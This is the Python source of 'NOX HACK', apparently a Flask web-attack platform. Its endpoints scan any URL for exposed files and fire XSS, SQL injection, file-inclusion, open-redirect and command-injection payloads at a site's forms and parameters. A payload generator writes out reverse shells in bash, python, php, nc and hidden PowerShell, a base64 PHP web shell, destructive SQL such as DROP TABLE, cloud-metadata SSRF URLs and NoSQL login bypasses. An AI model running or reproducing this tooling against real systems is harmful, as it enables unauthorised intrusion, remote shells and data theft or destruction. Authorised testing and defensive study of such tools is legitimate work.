#!/usr/bin/env python3
"""NOX HACK — web pentest platform."""
import json
import re
import time
from urllib.parse import urlparse, urljoin, urlencode

import requests
from flask import Flask, request, Response, jsonify, send_from_directory

NOX_TG = "https://t.me/Grh_shr7"
app = Flask(__name__)
TIMEOUT = 8
HEADERS = {"User-Agent": "Mozilla/5.0 (NOX-Pentest)"}


@app.after_request
def cors(resp):
    resp.headers["Access-Control-Allow-Origin"] = "*"
    resp.headers["Access-Control-Allow-Headers"] = "Content-Type"
    resp.headers["Access-Control-Allow-Methods"] = "GET, POST, OPTIONS"
    resp.headers["Cache-Control"] = "no-cache, no-store, must-revalidate"
    return resp


def _url(u):
    if not u or not u.strip():
        return None, "url required"
    u = u.strip()
    if not u.startswith(("http://", "https://")):
        u = "https://" + u
    try:
        p = urlparse(u)
        if not p.netloc:
            return None, "invalid url"
    except Exception:
        return None, "invalid url"
    return u, None


@app.route("/health")
def health():
    return jsonify({"ok": True, "tg": NOX_TG, "version": "2.0"})


# ==================== 1. رؤوس الأمان ====================
@app.route("/api/headers", methods=["POST"])
def api_headers():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, headers=HEADERS, allow_redirects=True)
    except requests.RequestException as ex:
        return jsonify({"error": str(ex)[:200]}), 502

    security = [
        "Content-Security-Policy", "Strict-Transport-Security",
        "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy",
        "Permissions-Policy", "X-XSS-Protection", "Cross-Origin-Opener-Policy",
        "Cross-Origin-Resource-Policy",
    ]
    present = [h for h in security if h in r.headers]
    missing = [h for h in security if h not in r.headers]
    return jsonify({
        "info": {
            "url": url, "status": r.status_code,
            "server": r.headers.get("Server", "?"),
            "content_type": r.headers.get("Content-Type", "?"),
            "size": len(r.content),
        },
        "present": present, "missing": missing,
        "score": round(len(present) / len(security) * 100),
    })


# ==================== 2. كشف التقنيات ====================
@app.route("/api/tech", methods=["POST"])
def api_tech():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, headers=HEADERS, allow_redirects=True)
    except requests.RequestException as ex:
        return jsonify({"error": str(ex)[:200]}), 502

    body = r.text[:300000].lower()
    h = r.headers
    tech = {
        "server": h.get("Server", "?"),
        "language": "unknown", "framework": "unknown",
        "cms": "unknown", "cdn": "unknown", "js_libs": [],
    }
    if "x-powered-by" in {k.lower() for k in h.keys()}:
        pb = h.get("X-Powered-By", "").lower()
        if "php" in pb: tech["language"] = "PHP"
        elif "asp" in pb: tech["language"] = "ASP.NET"
        elif "express" in pb: tech["language"] = "Node.js"
    if "<%@" in body[:5000]: tech["language"] = "ASP.NET"
    if "wp-content" in body: tech["cms"] = "WordPress"
    if "drupal" in body: tech["cms"] = "Drupal"
    if "joomla" in body: tech["cms"] = "Joomla"
    if "shopify" in body: tech["cms"] = "Shopify"
    if "__next_data__" in body: tech["framework"] = "Next.js"
    if "laravel" in body: tech["framework"] = "Laravel"
    if "react" in body: tech["js_libs"].append("React")
    if "vue" in body: tech["js_libs"].append("Vue")
    if "jquery" in body: tech["js_libs"].append("jQuery")
    if "bootstrap" in body: tech["js_libs"].append("Bootstrap")
    s = h.get("Server", "").lower()
    if "cloudflare" in s: tech["cdn"] = "Cloudflare"
    if "cloudfront" in str(h).lower(): tech["cdn"] = "CloudFront"
    if "akamai" in s: tech["cdn"] = "Akamai"
    if "nginx" in s and tech["cdn"] == "unknown": tech["cdn"] = "Nginx"
    return jsonify(tech)


# ==================== 3. كشف المجلدات ====================
@app.route("/api/dirs", methods=["POST"])
def api_dirs():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    dirs = ["admin", "login", "backup", ".git", ".env", "config", "phpmyadmin",
            "wp-admin", "wp-login.php", "api", "uploads", "logs", "test", "dev",
            "robots.txt", "sitemap.xml", ".htaccess", "server-status", "phpinfo.php",
            ".DS_Store", "web.config", "crossdomain.xml", ".svn", ".hg"]
    base = url.rstrip("/") + "/"
    found = []
    for d in dirs:
        try:
            r = requests.get(urljoin(base, d), timeout=5, verify=False,
                             headers=HEADERS, allow_redirects=False)
            if r.status_code in (200, 301, 302, 403):
                found.append({"path": d, "status": r.status_code, "size": len(r.content)})
            time.sleep(0.04)
        except Exception:
            pass
    return jsonify({"found": found, "total": len(dirs)})


# ==================== 4. فحص XSS ====================
@app.route("/api/xss", methods=["POST"])
def api_xss():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    try:
        from bs4 import BeautifulSoup
    except ImportError:
        return jsonify({"error": "beautifulsoup4 missing"}), 500
    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, headers=HEADERS, allow_redirects=True)
    except requests.RequestException as ex:
        return jsonify({"error": str(ex)[:200]}), 502

    payload = "<script>alert(1)</script>"
    soup = BeautifulSoup(r.text, "html.parser")
    forms = soup.find_all("form")
    results = []
    for i, f in enumerate(forms):
        action = f.get("action") or ""
        method = (f.get("method") or "get").lower()
        inputs = [x.get("name") for x in f.find_all(["input", "textarea"]) if x.get("name")]
        if not inputs:
            continue
        data_in = {n: payload for n in inputs}
        try:
            if method == "post":
                rr = requests.post(urljoin(url, action), data=data_in,
                                   timeout=TIMEOUT, verify=False, headers=HEADERS)
            else:
                rr = requests.get(urljoin(url, action), params=data_in,
                                  timeout=TIMEOUT, verify=False, headers=HEADERS)
            results.append({
                "i": i, "action": action or url, "method": method,
                "inputs": inputs, "vuln": payload in rr.text,
                "status": rr.status_code,
            })
        except requests.RequestException:
            pass
    return jsonify({"forms": results, "count": len(results), "payload": payload})


# ==================== 5. فحص SQLi ====================
@app.route("/api/sqli", methods=["POST"])
def api_sqli():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    try:
        from bs4 import BeautifulSoup
    except ImportError:
        return jsonify({"error": "beautifulsoup4 missing"}), 500
    try:
        r = requests.get(url, timeout=TIMEOUT, verify=False, headers=HEADERS, allow_redirects=True)
    except requests.RequestException as ex:
        return jsonify({"error": str(ex)[:200]}), 502

    payload = "'"
    sql_errors = [
        "you have an error in your sql syntax",
        "warning: mysql_", "unclosed quotation mark",
        "quoted string not properly terminated",
        "microsoft ole db provider",
        "postgresql.*error", "ora-01756", "sqlite.*error",
        "syntax error at or near", "unterminated quoted string",
    ]
    soup = BeautifulSoup(r.text, "html.parser")
    forms = soup.find_all("form")
    results = []
    for i, f in enumerate(forms):
        action = f.get("action") or ""
        method = (f.get("method") or "get").lower()
        inputs = [x.get("name") for x in f.find_all(["input", "textarea"]) if x.get("name")]
        if not inputs:
            continue
        data_in = {n: payload for n in inputs}
        try:
            if method == "post":
                rr = requests.post(urljoin(url, action), data=data_in,
                                   timeout=TIMEOUT, verify=False, headers=HEADERS)
            else:
                rr = requests.get(urljoin(url, action), params=data_in,
                                  timeout=TIMEOUT, verify=False, headers=HEADERS)
            low = rr.text.lower()
            hit = None
            for err in sql_errors:
                if re.search(err, low):
                    hit = err
                    break
            results.append({
                "i": i, "action": action or url, "method": method,
                "inputs": inputs, "vuln": bool(hit), "error": hit,
                "status": rr.status_code,
            })
        except requests.RequestException:
            pass
    return jsonify({"forms": results, "count": len(results), "payload": payload})


# ==================== 6. فحص LFI ====================
@app.route("/api/lfi", methods=["POST"])
def api_lfi():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    payloads = [
        "../../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "../../../../windows/win.ini",
        "php://filter/convert.base64-encode/resource=index.php",
    ]
    results = []
    for p in payloads:
        try:
            sep = "&" if "?" in url else "?"
            test = url + sep + "file=" + p
            r = requests.get(test, timeout=TIMEOUT, verify=False,
                             headers=HEADERS, allow_redirects=False)
            low = r.text.lower()
            hit = ("root:x:0:0" in low or "[extensions]" in low
                   or "c:\\windows" in low)
            results.append({"payload": p, "vuln": hit, "status": r.status_code})
        except requests.RequestException:
            pass
    return jsonify({"payloads": results, "count": len(results)})


# ==================== 7. فحص Open Redirect ====================
@app.route("/api/redirect", methods=["POST"])
def api_redirect():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    payloads = [
        "//evil.com", "https://evil.com", "//evil.com/%2f..",
        "https://evil.com@target.com", "/\\evil.com",
    ]
    results = []
    for p in payloads:
        try:
            sep = "&" if "?" in url else "?"
            test = url + sep + "url=" + p
            r = requests.get(test, timeout=TIMEOUT, verify=False,
                             headers=HEADERS, allow_redirects=False)
            loc = r.headers.get("Location", "")
            hit = "evil.com" in loc
            results.append({
                "payload": p, "vuln": hit, "status": r.status_code,
                "location": loc[:120],
            })
        except requests.RequestException:
            pass
    return jsonify({"payloads": results, "count": len(results)})


# ==================== 8. فحص Command Injection ====================
@app.route("/api/cmdi", methods=["POST"])
def api_cmdi():
    data = request.get_json(force=True, silent=True) or {}
    url, e = _url(data.get("url", ""))
    if e:
        return jsonify({"error": e}), 400
    payloads = [
        "; id", "| id", "`id`", "&& id", "|| id", "$(id)",
    ]
    results = []
    for p in payloads:
        try:
            sep = "&" if "?" in url else "?"
            test = url + sep + "cmd=" + p
            r = requests.get(test, timeout=TIMEOUT, verify=False, headers=HEADERS)
            hit = "uid=" in r.text and "gid=" in r.text
            results.append({"payload": p, "vuln": hit, "status": r.status_code})
        except requests.RequestException:
            pass
    return jsonify({"payloads": results, "count": len(results)})


# ==================== 9. توليد حمولات ====================
@app.route("/api/generate", methods=["POST"])
def api_generate():
    data = request.get_json(force=True, silent=True) or {}
    kind = data.get("kind", "")
    param = data.get("param", "127.0.0.1")
    port = data.get("port", 4444)
    payloads = {}

    if kind == "reverse_shell":
        ip = param or "127.0.0.1"
        payloads = {
            "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "python": f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
            "php": f"php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "nc": f"nc {ip} {port} -e /bin/sh",
            "powershell": f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}}\"",
        }
    elif kind == "sql":
        payloads = {
            "auth_bypass": "' OR '1'='1' -- ",
            "auth_bypass2": "admin'--",
            "union": "' UNION SELECT NULL,NULL,NULL-- ",
            "time": "' OR SLEEP(5)-- ",
            "error": "' AND 1=CONVERT(int,@@version)-- ",
            "stacked": "'; DROP TABLE users;-- ",
            "blind": "' AND SUBSTRING(@@version,1,1)='5'-- ",
        }
    elif kind == "xss":
        payloads = {
            "basic": "<script>alert(1)</script>",
            "img": "<img src=x onerror=alert(1)>",
            "svg": "<svg onload=alert(1)>",
            "body": "<body onload=alert(1)>",
            "iframe": "<iframe src=javascript:alert(1)>",
            "input": "\" autofocus onfocus=alert(1) x=\"",
            "polyglot": "javascript:alert(1)//",
        }
    elif kind == "lfi":
        payloads = {
            "etc_passwd": "../../../../etc/passwd",
            "etc_passwd2": "....//....//....//etc/passwd",
            "proc": "/proc/self/environ",
            "php_filter": "php://filter/convert.base64-encode/resource=index.php",
            "data": "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
        }
    elif kind == "ssrf":
        payloads = {
            "localhost": "http://127.0.0.1:80/",
            "metadata": "http://169.254.169.254/latest/meta-data/",
            "file": "file:///etc/passwd",
            "gopher": "gopher://127.0.0.1:6379/_INFO",
            "dict": "dict://127.0.0.1:11211/stats",
        }
    elif kind == "rce":
        payloads = {
            "semicolon": "; id",
            "pipe": "| id",
            "backticks": "`id`",
            "and": "&& id",
            "or": "|| id",
            "newline": "%0a id",
        }
    elif kind == "nosql":
        payloads = {
            "auth": '{"$ne": null}',
            "auth2": '{"$gt": ""}',
            "regex": '{"$regex": ".*"}',
            "where": '{"$where": "this.password == this.password"}',
        }
    return jsonify({"kind": kind, "param": param, "payloads": payloads, "count": len(payloads)})


@app.route("/")
def index():
    return send_from_directory("public", "index.html")


application = app